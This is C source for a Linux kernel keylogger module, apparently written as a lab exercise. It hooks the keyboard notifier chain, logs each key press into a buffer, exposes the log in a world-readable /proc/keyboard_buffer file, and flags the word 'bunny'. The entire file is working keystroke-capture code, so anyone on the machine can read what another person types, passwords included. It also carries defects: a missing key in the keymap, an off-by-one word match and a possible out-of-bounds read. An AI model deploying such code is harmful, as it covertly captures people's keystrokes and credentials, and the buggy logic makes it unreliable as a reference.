/*  
 *  key_stroke_logger 
 *  insmod ./key_stroke_logger.ko //to insert module
 *  rmmod key_stroke_logger     //to remove module
 *  sudo dmesg | tail  //to see kernel messages
 *  lsmod | grep key_stroke_logger  //to see if module is loaded
 *  sudo  cat /proc/keyboard_buffer //to print out the logged keys
 *  sudo dmesg | tail -n 20 //see kernel messages
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/slab.h>
#include <linux/proc_fs.h>
#include <linux/uaccess.h>
#include <linux/keyboard.h>
#include "circular_buffer.h"
#include <linux/input-event-codes.h>
#include <linux/kd.h>      // for kd_mksound()

#define PROC_NAME "keyboard_buffer"

static C_BUFFER kb_buffer;
static struct proc_dir_entry *proc_entry;

//This keymap is needed since linux keystroke values is not the same as ASCII value
static const char keymap[256] = {
    [KEY_A] = 'a',
    [KEY_B] = 'b',
    [KEY_C] = 'c',
    [KEY_D] = 'd',
    [KEY_E] = 'e',
    [KEY_F] = 'f',
    [KEY_G] = 'g',
    [KEY_H] = 'h',
    [KEY_I] = 'i',
    [KEY_J] = 'j',
    [KEY_K] = 'k',
    [KEY_L] = 'l',
    [KEY_M] = 'm',
    [KEY_N] = 'n',
    [KEY_O] = 'o',
    [KEY_P] = 'p',
    [KEY_Q] = 'q',
    [KEY_R] = 'r',
    [KEY_S] = 's',
    [KEY_T] = 't',
    [KEY_U] = 'u',
    [KEY_V] = 'v',
    [KEY_W] = 'w',
    [KEY_X] = 'x',
    [KEY_Y] = 'y',
    [KEY_Z] = 'z',
    [KEY_SPACE] = ' ',
    [KEY_1] = '1',
    [KEY_3] = '3',
	[KEY_4] = '4',
	[KEY_5] = '5',
	[KEY_6] = '6',
	[KEY_7] = '7',
	[KEY_8] = '8',
	[KEY_9] = '9',
	[KEY_0] = '0'

};

char *illegal_word = "bunny";
int count = 0;


/* --- procfs read --- */
static ssize_t proc_read(struct file *file, char __user *buf,
                         size_t count, loff_t *ppos)
{
    char c;
    size_t i;

    for (i = 0; i < count; i++) {
        if (cbuf_get(&kb_buffer, &c) < 0)
            break;
        if (copy_to_user(buf + i, &c, 1))
            return -EFAULT;
    }
    return i;
}

static const struct proc_ops proc_fops = {
    .proc_read = proc_read,
};

/* --- keyboard notifier --- */
static int kb_notifier_cb(struct notifier_block *nb,
                          unsigned long action, void *data)
{
    struct keyboard_notifier_param *param = data;

    if (action == KBD_KEYCODE && param->down) {
		char ch = keymap[param->value];

		if (ch) {
    		cbuf_put(&kb_buffer, ch);
		}	
		if (ch == illegal_word[count]) {
			count++;
		} else {
			count=0;
		}
		(count==4) ? printk("Illegal word!") : (void)0;
    }
    return NOTIFY_OK;
}

static struct notifier_block kb_nb = {
    .notifier_call = kb_notifier_cb
};

/* --- module init --- */
static int __init kb_buffer_init(void)
{
    int ret;

    ret = cbuf_init(&kb_buffer);
    if (ret)
        return ret;

    proc_entry = proc_create(PROC_NAME, 0444, NULL, &proc_fops);
    if (!proc_entry) {
        cbuf_free(&kb_buffer);
        return -ENOMEM;
    }

    register_keyboard_notifier(&kb_nb);

    pr_info("keyboard_buffer module loaded\n");
    return 0;
}

/* --- module exit --- */
static void __exit kb_buffer_exit(void)
{
    unregister_keyboard_notifier(&kb_nb);
    proc_remove(proc_entry);
    cbuf_free(&kb_buffer);

    pr_info("keyboard_buffer module unloaded\n");
}

module_init(kb_buffer_init);
module_exit(kb_buffer_exit);


MODULE_LICENSE("GPL");
MODULE_AUTHOR("DT");
MODULE_DESCRIPTION("Keyboard buffer via circular buffer");
MODULE_VERSION("1.0");
